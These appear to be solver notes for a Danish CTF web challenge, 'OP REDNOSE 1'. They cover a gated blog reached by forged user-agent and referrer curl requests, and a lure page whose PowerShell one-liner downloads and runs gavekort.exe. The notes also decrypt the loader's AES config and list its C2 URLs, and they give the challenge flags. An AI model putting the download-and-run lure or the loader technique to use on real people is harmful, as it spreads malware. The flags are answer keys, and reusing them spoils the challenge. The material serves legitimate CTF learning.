# OP REDNOSE 1: Kun for de artige (challenge 27, easy/web, 781 pts, 11 solves)

Story: the analyst searched for a gift-card template ("skabelon til gavekort") and
hit a craft blog called kreablog that offered a "gavekortsgenerator" program,
GranLoader. The page is gone and they cannot find it again. Hint: "Mon Rootolph
blokerer uartige analytikere?" (Is Rootolph blocking naughty analysts?)

## Instance

`./bin/ctf instance 27 create` gives two hosts on the same deployment id:

- search: `https://search-op-rednose-1-kun-for-artige-<deployment>-ctf.challs.challenges-nc3ctf.dk`
  ("Nissle - find det, du mangler til jul", `x-powered-by: PHP/8.4.28`)
- blog: `https://blog-op-rednose-1-kun-for-artige-<deployment>-ctf.challs.challenges-nc3ctf.dk`
  ("Juleklip - ideer til decemberdage")

## How the pieces fit

1. **Search engine** `GET /?q=...`. Matching is whole-word against a small
   fixed index, not substring (`jul`, `gav`, `mac` all return nothing). Known
   index entries and the queries that surface them:
   - `gavekort`, `skabelon`, `julegavekort skabelon`, `klip gavekort`,
     `gavekort print` -> the three Juleklip pages
   - `nice`, `sikkerhed`, `security`, `northpolesec` -> the Google/North Pole
     Security Santa entries and Google Santa Tracker
   The home page offers `julegavekort+skabelon`, `julemanden`, `papirstjerner`,
   `pebernoodder`, `sikkerhed`. Crawler used: `./bin/rednose -host <search>`
   (`challenges/OP_REDNOSE_1_Kun_for_de_artige/solver/rednose`), which BFS-expands query words from result titles and
   snippets; it found 7 unique URLs and no hidden one.
2. **Blog** root links only `/`, `/assets/jul.css`, `/papirstjerner`,
   `/pebernoedder`. The gift-card post is `/julegavekort/`, which loads
   `/julegavekort/besoegsfilter.js`.
3. **The gate** (`tmp/besoeg.js`, 630 bytes): the post replaces itself with
   `download.php` only when all three hold:
   - `navigator.userAgent.includes("Polarulv/2412")` (Rootolph = polar wolf)
   - `document.referrer` origin equals the `<meta name="search-origin">` value,
     i.e. the search host
   - no `julebesoeg` cookie yet ("first visit")

   So the replay that works:

   ```sh
   UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Polarulv/2412'
   curl -A "$UA" -e "$SEARCH/?q=gavekort" "$BLOG/julegavekort/"   # starts the session
   curl -A "$UA" -e "$BLOG/julegavekort/" -b jar "$BLOG/julegavekort/download.php"
   ```

   Note `download.php` returns 404 unless the post was fetched first on the
   same `PHPSESSID`, so the two requests must share a cookie jar.
4. **download.php** renders the missing page: eyebrow "Kun for de artige",
   heading "Download gavekortsgenerator", and a `Win+R` command that runs
   `powershell -NoProfile -Command "$p=Join-Path $env:TEMP 'gavekort.exe'; iwr
   'https://blog-.../downloads/gavekort.exe' -OutFile $p; Start-Process $p"`.
5. **Payload** `work/gavekort.exe` (132116 bytes, sha256
   `ff50b511ce3a2afaf00d464d6d66ef201e3a3dcf65b700c821650f74488db4ea`): PE32+
   console x86-64, MinGW, 19 sections, DWARF present, 146 functions. It is the
   CTF's Gootloader analogue. Imports: `bcrypt.dll` (BCrypt*), KERNEL32
   (`FindResourceA`, `LoadResource`, `LockResource`, `SizeofResource`,
   `WriteFile`, `VirtualProtect`), `msvcrt`. Strings show `checkin` and
   `"cmd":"`, i.e. a JSON check-in to a C2.

## Payload internals (Ghidra)

`main` (`0x1400015A5`):

1. `FindResourceA(NULL, 101, RT_RCDATA=10)` -> `LoadResource` -> `LockResource`,
   `SizeofResource`.
2. Checks: size >= 0x1a, first 4 bytes == `GLCF` (`DAT_140005010`), u16 at +4
   == 1 (version), u32 at +6 == payload length == size - 0x1a.
3. Key material: bytes +10..+17 and +18..+25 form the 16-byte CBC IV
   (`local_68`/`local_60`); ciphertext starts at +0x1a.
4. `BCryptOpenAlgorithmProvider(AES)`, `ChainingModeCBC`, key from
   `DAT_140005000` (16 bytes), `BCryptDecrypt` with no padding flag, then
   `validate_configuration` and `run_client`.

Other functions worth reading: `validate_configuration` `0x140001504`,
`process_jobs` `0x140001935`, `post_to_proxy` `0x140002000`,
`read_u16`/`read_u32` `0x140001490`/`0x1400014B7`.

## Decrypting the config

`./bin/glcf -path work/gavekort.exe -out tmp/glcf.json` (`challenges/OP_REDNOSE_2_Paa_den_groenne_gren/solver/glcf`) parses the
PE resource directory for type 10 / name 101, maps the RVA through the section
table, reads the IV from the blob and the AES-128 key from `.rdata`
(vaddr `0x140005000`, file offset `0x2e00`), and AES-128-CBC-decrypts.

Output for this deployment (RVA `0xb058`, size 282, payload 256):

```
key = 68644c1dc3051842d468b32f3e0130d0
name            GranLoader
version         2.6.1
id              GL-PUB-6A90
campaign        RR-0426
install id      RR-GAVEKORT-26
pubkey          32 random bytes
c2 list         https://pebernoedder.gavepapir.nc3/juleproxy.php
                https://strikkenissen.gavepapir.nc3/juleproxy.php
flag candidate  NC3{slaedens_rute_stod_i_konfigurationen}
```

## Status

**Solved 01.12** with `NC3{gonna_find_out_who's_naughty_or_nice}` (the license
code on the gated `download.php` page). The config string
`NC3{slaedens_rute_stod_i_konfigurationen}` is a decoy: incorrect for 27 and 28.

## Open threads

- DNS for `*.gavepapir.nc3` does not resolve from this machine (`getent` empty),
  so either run the exe under Wine (its `wine` is at `/usr/bin/wine`, prefix
  `tmp/wine`) and capture what it sends, or reproduce the check-in in Go once
  `post_to_proxy`/`process_jobs` are read.
- The check-in is JSON with a `checkin` field and the response carries `cmd`,
  so the flag is probably the command text or a `cmd` value.
- `download.php` 404s without a preceding `/julegavekort/` on the same session.
